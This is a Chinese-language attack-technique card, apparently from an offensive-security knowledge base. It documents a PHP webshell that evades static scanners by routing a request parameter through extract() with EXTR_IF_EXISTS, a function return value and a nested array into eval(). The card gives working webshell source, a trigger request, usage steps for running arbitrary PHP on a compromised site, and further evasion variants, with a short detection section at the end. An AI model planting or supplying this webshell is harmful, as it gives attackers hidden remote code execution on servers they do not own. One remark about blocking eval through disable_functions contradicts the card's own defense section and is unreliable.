---
id: web-php-rce-webshell-extract-if-exists-predeclared-var-eval
title: WebShell 免杀组合：EXTR_IF_EXISTS 只覆盖已声明的局部变量，请求参数经函数返回值与嵌套数组两级下标洗进 eval
type: scenario
domain: web
path: web/php/rce
technique: extract-exists-predeclared-local-overwrite-nested-array-eval
tags:
- php
- webshell
- evasion
- waf-bypass
- extract
- eval
- dshield
- data-flow-obfuscation
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1242
  verified_at: '2026-12-14T11:16:58+08:00'
  notes: 已对照原文与 img/01.png 核对：base64 样例逐字解码与卡片 PoC 一致（外层键 xmsl、内层键 xswl、eval([1]["xswl"])）；EXTR_IF_EXISTS 只覆盖已声明局部变量  的语义与利用步骤正确；D盾 2.1.5.4 截图确认扫描 ddw.php 与 test.php 两文件仅 test.php 被检出（级别5 eval'6）、ddw.php 未检出；dedup 全为 related，与默认 EXTR_OVERWRITE+array_map 卡非同一条链；未设 affected_versions（PHP 4.2+ 为能力前提非组件受影响版本）
url: /docs/web/php/rce/web-php-rce-webshell-extract-if-exists-predeclared-var-eval/
draft: false
kb_aliases:
- EXTR_IF_EXISTS 免杀
- extract 限定已存在变量
- 预声明变量覆盖绕过
- 嵌套数组下标 eval
- 函数返回值洗数据流
- D盾 未检出组合样例
---

## 一句话结论

静态查杀对"变量覆盖 + 代码执行"的匹配通常锚定 `extract($_REQUEST)` 这类直接把请求数组导入符号表的写法；改用 `extract($arr, EXTR_IF_EXISTS)` 只覆盖**函数内已预先声明**的局部变量（如 `$ddw = null;`），把 `$_REQUEST['pass']` 经"数组字面量 → 函数返回值 → 嵌套数组元素"两跳后才交给 `eval($aaa[1]["xswl"])`，请求参数与 eval 之间不再有直接数据流，D盾等静态查杀对整份组合样例未检出（同目录的 `eval` 直写马被检出）。

## 原理

- **EXTR_IF_EXISTS 的语义**：`extract($array, EXTR_IF_EXISTS)` 只把数组中与当前作用域**已存在变量**同名的键赋值过去，不会新建变量。经典免杀思路是让 `$ddw` 先以 `null` 声明，`extract` 后它被请求参数覆盖——对静态规则而言，`extract` 的输入是本地构造的数组字面量而不是 `$_GET/$_POST/$_REQUEST`，且带 `EXTR_IF_EXISTS` 标志，匹配"`extract($_REQUEST)` 一键变量覆盖"的规则不会命中。
- **数据流被拆成多跳**：`$_REQUEST['pass']` → `$tql = array("ddw" => ...)` → `extract` 覆盖 `$ddw` → `return $ddw` → `array("xswl" => fff())` → `$aaa[1]["xswl"]` → `eval(...)`。eval 的参数是嵌套数组的第二级元素，不是任何超全局变量，规则里 "`eval($_POST[...])` / `eval($x)` 且 $x 来自请求" 的直接污点链在词法层面断开。
- **条件门控**：只有 `$_GET['key'] === 'hash'` 时才执行 extract，否则 `$ddw` 保持 `null`、`eval(null)` 无动作；样例同时在 `$aaa` 构造上套 `isset($_GET['key'])`，正常访问页面时不产生任何敏感行为，进一步降低动态沙箱与语法特征的命中面。
- **效果验证**：原文用 D盾 2.1.5.4 同时扫描 `ddw.php`（本组合样例，未检出）与 `test.php`（`eval` 直写一句话，级别 5 检出，说明 `eval'6`），证明该组合在当时的静态查杀下可用。
- **适用边界**：`EXTR_IF_EXISTS` 自 PHP 4.2 起可用，PHP7.2 之后 `assert` 退化为结构不影响本链（用的是 eval）；本质是**语法与数据流层面的静态免杀**，不改变 eval 执行任意代码的事实，动态检测（RASP hook eval、流量里 pass 参数为 PHP 代码）仍然有效。

## 触发条件

- 目标为 PHP 站点（PHP 4.2+ 均可），攻击者能将上述 WebShell 文件写入 Web 目录（上传/包含/写文件任一方式）。
- WebShell 文件可被 HTTP 访问，攻击者能控制 `pass`（待执行代码）与 `key=hash`（门控参数）。
- 查杀手段以静态特征匹配为主（如 D盾类工具），未部署对 eval 的运行时 hook 或语义级污点分析。

## 利用步骤

1. 将组合样例保存为 `.php` 文件并上传/写入目标 Web 目录。
2. 请求 `ddw.php?key=hash&pass=phpinfo();` 验证执行：`$ddw` 被覆盖为 `phpinfo();`，经返回值与嵌套数组进入 eval。
3. 后续把 `pass` 换成任意 PHP 代码（命令执行、文件管理），每请求需同时带 `key=hash`。
4. 若需继续免杀，可把裸 `eval` 换成类方法调用、把 `$aaa` 键名/层数再变形——组合方式可任意叠加。

## PoC

```php
<?php
# ?key=hash&pass=phpinfo();
function fff(){
    $tql = array("ddw" => $_REQUEST['pass']);
    $ddw = null;                                   // 先声明，EXTR_IF_EXISTS 才会覆盖
    if ($_GET['key'] === 'hash')
        extract($tql, EXTR_IF_EXISTS);
    return $ddw;
}
$aaa = isset($_GET['key']) ? array('xmsl', array("xswl" => fff())) : null;
eval($aaa[1]["xswl"]);
```

```http
GET /ddw.php?key=hash&pass=phpinfo(); HTTP/1.1
Host: <target>
```

## 变体与关联

- 变体：`extract` 的数组来源可换成 `parse_str`/`foreach` 构造；`EXTR_IF_EXISTS` 可换成 `EXTR_SKIP` 等标志，同样只做"局部已声明变量覆盖"。
- 变体：函数返回值的下一跳可换任意聚合结构（对象属性、类静态成员、闭包返回值），只要 eval 参数不直接引用超全局变量。
- 关联：[[web-php-rce-array-column-implode-extract-array-map-webshell-bypass]]（默认 `EXTR_OVERWRITE` + `array_map` 的 extract 家族卡，直接覆盖全部同名变量）；[[web-php-rce-webshell-obscure-callback-uintersect]]、[[ai-security-prompt-injection-ai-webshell-detector-structural-blindspots]]（其它结构级免杀与 AI 检测盲区）。
- 边界：静态免杀不等于可用性——目标若禁用 eval（disable_functions）或部署 RASP，本链失效；文件本身仍需先落地。

## 检测与防御

- 代码审计：同时检索 `extract(`/`parse_str(` 与 `eval(`/`assert(`/`preg_replace /e`，关注第二个参数为 `EXTR_IF_EXISTS/EXTR_SKIP` 的调用及 eval 参数的来源链，不只看直接超全局引用。
- 静态查杀：对"函数返回值 → 数组元素 → eval"做跨语句污点追踪，而非单语句正则；将 `extract` 全家族（含带 flag 参数）列入敏感 sink。
- 运行时：RASP/php.ini 禁用 eval（`disable_functions` 对 eval 无效，需 suhosin/RASP），监控请求参数中出现 PHP 语法（`;`、`$`、函数名括号）的高频访问。
- 运维：Web 目录文件完整性监控，发现新增 .php 立即告警；日志检索同一文件带固定 `key=` 门控参数的重复请求。
